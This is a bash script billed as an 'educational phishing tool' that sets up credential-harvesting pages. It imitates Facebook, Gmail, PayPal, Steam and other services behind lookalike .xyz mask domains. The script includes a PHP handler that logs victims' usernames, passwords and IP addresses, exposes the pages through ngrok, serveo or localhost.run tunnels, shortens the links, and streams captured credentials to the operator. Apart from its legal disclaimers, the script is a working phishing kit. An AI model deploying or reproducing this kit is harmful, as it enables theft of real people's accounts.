#!/bin/bash

# ============================================
# Educational Phishing Tool - For Security Research Only
# Author: Security Researcher
# Version: 2.0
# Legal Use Only in Controlled Environments
# ============================================

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# Global variables
website=""
mask_url=""
tunnel_option=""
port="8080"
local_ip=""
public_ip=""

# Function to display banner
display_banner() {
    clear
    echo -e "${CYAN}"
    echo "╔══════════════════════════════════════════════════╗"
    echo "║    SECURITY TESTING TOOL - EDUCATIONAL PURPOSES  ║"
    echo "║        Authorized Testing Only                   ║"
    echo "╚══════════════════════════════════════════════════╝"
    echo -e "${NC}"
    echo -e "${RED}WARNING: For legal use only in controlled environments${NC}"
    echo ""
}

# Function to check dependencies
check_dependencies() {
    echo -e "${YELLOW}[*] Checking dependencies...${NC}"
    
    dependencies=("php" "curl" "wget" "ssh")
    
    for dep in "${dependencies[@]}"; do
        if ! command -v $dep &> /dev/null; then
            echo -e "${RED}[!] $dep is not installed${NC}"
            read -p "Install it? (y/n): " choice
            if [[ $choice == "y" ]]; then
                sudo apt-get install -y $dep
            fi
        else
            echo -e "${GREEN}[+] $dep is installed${NC}"
        fi
    done
}

# Function to get IP addresses
get_ip_addresses() {
    local_ip=$(hostname -I | awk '{print $1}')
    public_ip=$(curl -s ifconfig.me)
    
    echo -e "${BLUE}[*] Local IP: $local_ip${NC}"
    echo -e "${BLUE}[*] Public IP: $public_ip${NC}"
}

# Function to setup phishing site
setup_site() {
    website=$1
    mask=$2
    
    echo -e "${GREEN}[+] Setting up $website phishing page${NC}"
    
    # Create directory for the site
    mkdir -p sites/$website
    cd sites/$website
    
    # Copy template based on website
    case $website in
        "facebook")
            cp ../../templates/facebook/* .
            ;;
        "instagram")
            cp ../../templates/instagram/* .
            ;;
        "gmail")
            cp ../../templates/gmail/* .
            ;;
        *)
            echo -e "${YELLOW}[!] Using default template${NC}"
            cp ../../templates/default/* .
            ;;
    esac
    
    # Replace placeholders in HTML
    sed -i "s|{{MASK_URL}}|$mask|g" index.html
    sed -i "s|{{WEBSITE}}|$website|g" index.html
    
    cd ../..
    echo -e "${GREEN}[+] Site setup completed${NC}"
}

# Function to start local server
start_local_server() {
    echo -e "${YELLOW}[*] Starting PHP server on port $port...${NC}"
    cd sites/$website
    php -S $local_ip:$port > /dev/null 2>&1 &
    server_pid=$!
    cd ../..
    
    echo -e "${GREEN}[+] Server started with PID: $server_pid${NC}"
    echo -e "${GREEN}[+] Local URL: http://$local_ip:$port${NC}"
}

# Function to create ngrok tunnel
start_ngrok_tunnel() {
    echo -e "${YELLOW}[*] Starting ngrok tunnel...${NC}"
    
    if ! command -v ngrok &> /dev/null; then
        echo -e "${RED}[!] ngrok is not installed${NC}"
        echo "Download from: https://ngrok.com/download"
        return 1
    fi
    
    # Start ngrok
    ngrok http $port > /dev/null 2>&1 &
    ngrok_pid=$!
    sleep 5
    
    # Get ngrok URL
    ngrok_url=$(curl -s http://localhost:4040/api/tunnels | grep -o 'https://[^"]*\.ngrok.io')
    
    if [ -z "$ngrok_url" ]; then
        echo -e "${RED}[!] Failed to get ngrok URL${NC}"
        return 1
    fi
    
    echo -e "${GREEN}[+] Ngrok URL: $ngrok_url${NC}"
    echo -e "${GREEN}[+] Masked URL: $mask_url${NC}"
    
    # Create shortened URL (optional)
    create_short_url $ngrok_url
}

# Function to create short URL
create_short_url() {
    original_url=$1
    echo -e "${YELLOW}[*] Creating short URL...${NC}"
    
    # Using is.gd service
    short_url=$(curl -s "https://is.gd/create.php?format=simple&url=$original_url")
    
    if [ $? -eq 0 ]; then
        echo -e "${GREEN}[+] Short URL: $short_url${NC}"
    else
        echo -e "${RED}[!] Failed to create short URL${NC}"
    fi
}

# Function to display tunnel menu
tunnel_menu() {
    display_banner
    echo -e "${CYAN}[ TUNNEL OPTIONS ]${NC}"
    echo "1. Localhost"
    echo "2. Ngrok"
    echo "3. Serveo"
    echo "4. Localhost.run"
    echo "5. Cloudflare Tunnel"
    echo -e "${RED}6. Exit${NC}"
    echo ""
    
    read -p "Select tunnel option [1-6]: " tunnel_option
    
    case $tunnel_option in
        1)
            start_local_server
            ;;
        2)
            start_ngrok_tunnel
            ;;
        3)
            start_serveo_tunnel
            ;;
        4)
            start_localhost_run
            ;;
        5)
            start_cloudflare_tunnel
            ;;
        6)
            echo "Exiting..."
            exit 0
            ;;
        *)
            echo "Invalid option"
            tunnel_menu
            ;;
    esac
}

# Function to start serveo tunnel
start_serveo_tunnel() {
    echo -e "${YELLOW}[*] Starting Serveo tunnel...${NC}"
    ssh -R 80:localhost:$port serveo.net
}

# Function to start localhost.run
start_localhost_run() {
    echo -e "${YELLOW}[*] Starting localhost.run tunnel...${NC}"
    ssh -R 80:localhost:$port ssh.localhost.run
}

# Function to collect credentials
collect_credentials() {
    echo -e "${YELLOW}[*] Waiting for credentials...${NC}"
    echo -e "${GREEN}[+] Credentials will be saved to: sites/$website/credentials.txt${NC}"
    
    # Simple log viewer
    tail -f sites/$website/credentials.txt 2>/dev/null || echo "No credentials yet"
}

# Main menu function
main_menu() {
    display_banner
    get_ip_addresses
    
    echo -e "${CYAN}[ MAIN MENU ]${NC}"
    echo "1. Facebook"
    echo "2. Instagram"
    echo "3. Gmail/Google"
    echo "4. Microsoft"
    echo "5. Netflix"
    echo "6. PayPal"
    echo "7. Twitter"
    echo "8. Steam"
    echo "9. WhatsApp"
    echo "10. Custom Site"
    echo -e "${RED}0. Exit${NC}"
    echo ""
    
    read -p "Select target [0-10]: " choice
    
    case $choice in
        1)
            website="facebook"
            mask_url="https://facebook-security-verification.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        2)
            website="instagram"
            mask_url="https://instagram-account-confirm.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        3)
            website="gmail"
            mask_url="https://google-account-security.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        4)
            website="microsoft"
            mask_url="https://microsoft-onedrive-upgrade.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        5)
            website="netflix"
            mask_url="https://netflix-premium-plan.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        6)
            website="paypal"
            mask_url="https://paypal-verification-required.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        7)
            website="twitter"
            mask_url="https://twitter-blue-verification.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        8)
            website="steam"
            mask_url="https://steam-guard-required.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        9)
            website="whatsapp"
            mask_url="https://whatsapp-web-login.xyz"
            setup_site $website $mask_url
            tunnel_menu
            ;;
        10)
            read -p "Enter website name: " custom_website
            read -p "Enter mask URL: " custom_mask
            website=$custom_website
            mask_url=$custom_mask
            setup_site $website $mask_url
            tunnel_menu
            ;;
        0)
            echo "Exiting..."
            exit 0
            ;;
        *)
            echo "Invalid option"
            sleep 2
            main_menu
            ;;
    esac
}

# Function to create templates
create_templates() {
    echo -e "${YELLOW}[*] Creating templates...${NC}"
    
    # Create template directories
    mkdir -p templates/{facebook,instagram,gmail,default}
    
    # Create simple HTML template
    cat > templates/default/index.html << EOF
<!DOCTYPE html>
<html>
<head>
    <title>Account Verification Required</title>
    <style>
        body { font-family: Arial, sans-serif; text-align: center; padding: 50px; }
        .container { max-width: 400px; margin: auto; padding: 20px; border: 1px solid #ddd; border-radius: 10px; }
        input { width: 100%; padding: 10px; margin: 10px 0; }
        button { background: #007bff; color: white; padding: 10px 20px; border: none; border-radius: 5px; }
    </style>
</head>
<body>
    <div class="container">
        <h2>Account Verification Required</h2>
        <p>Please verify your account to continue</p>
        <form method="POST">
            <input type="text" name="username" placeholder="Username/Email" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Verify Account</button>
        </form>
    </div>
</body>
</html>
EOF

    # Create PHP script to save credentials
    cat > templates/default/save.php << EOF
<?php
\$file = 'credentials.txt';
\$username = \$_POST['username'] ?? '';
\$password = \$_POST['password'] ?? '';
\$ip = \$_SERVER['REMOTE_ADDR'];
\$date = date('Y-m-d H:i:s');

if (!empty(\$username) && !empty(\$password)) {
    \$data = "Date: \$date | IP: \$ip | Username: \$username | Password: \$password\\n";
    file_put_contents(\$file, \$data, FILE_APPEND);
    
    // Redirect to real site (Educational purposes only)
    header('Location: https://google.com');
    exit();
}
?>
EOF
}

# Cleanup function
cleanup() {
    echo -e "${YELLOW}[*] Cleaning up...${NC}"
    pkill -f "php -S" 2>/dev/null
    pkill ngrok 2>/dev/null
    echo -e "${GREEN}[+] Cleanup completed${NC}"
}

# Main execution
trap cleanup EXIT

# Check if running as root
if [[ $EUID -eq 0 ]]; then
    echo -e "${RED}[!] Do not run as root!${NC}"
    exit 1
fi

# Display legal warning
echo -e "${RED}"
echo "=============================================="
echo "LEGAL WARNING:"
echo "This tool is for educational purposes only."
echo "Use only in controlled environments you own."
echo "Unauthorized access is illegal."
echo "=============================================="
echo -e "${NC}"

read -p "I understand and agree (y/n): " agreement
if [[ $agreement != "y" ]]; then
    echo "Exiting..."
    exit 0
fi

# Initialize
check_dependencies
create_templates

# Start main menu
while true; do
    main_menu
    collect_credentials
    
    read -p "Press Enter to return to main menu or 'q' to quit: " cont
    if [[ $cont == "q" ]]; then
        break
    fi
done

cleanup
